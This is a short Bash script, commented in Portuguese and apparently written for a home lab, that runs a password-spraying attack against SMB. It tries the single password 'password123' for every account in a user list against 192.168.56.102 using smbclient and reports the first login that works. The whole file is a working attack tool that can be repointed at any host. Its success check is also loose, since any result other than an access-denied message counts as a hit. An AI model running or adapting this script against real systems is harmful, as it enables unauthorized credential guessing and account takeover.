#!/bin/bash
# Script simples para Password Spraying no SMB
# Alvo: 192.168.56.102
# Senha Comum: password123

TARGET_IP="192.168.56.102"
COMMON_PASS="password123"
USER_LIST="assets/smb_users.txt"

echo "Iniciando Password Spraying em $TARGET_IP com a senha: $COMMON_PASS"
echo "------------------------------------------------------------------"

for user in $(cat $USER_LIST); do
    echo "[+] Testando usuário: $user"
    smbclient //"$TARGET_IP"/IPC\$ -U "$user%$COMMON_PASS" -c "ls" 2>/dev/null | grep "NT_STATUS_ACCESS_DENIED"
    
    if [ $? -ne 0 ]; then
        echo "✅ Credencial Válida Encontrada: $user:$COMMON_PASS"
        echo "------------------------------------------------------------------"
        exit 0
    fi
done

echo "------------------------------------------------------------------"
echo "[-] Nenhuma credencial válida encontrada com a senha $COMMON_PASS."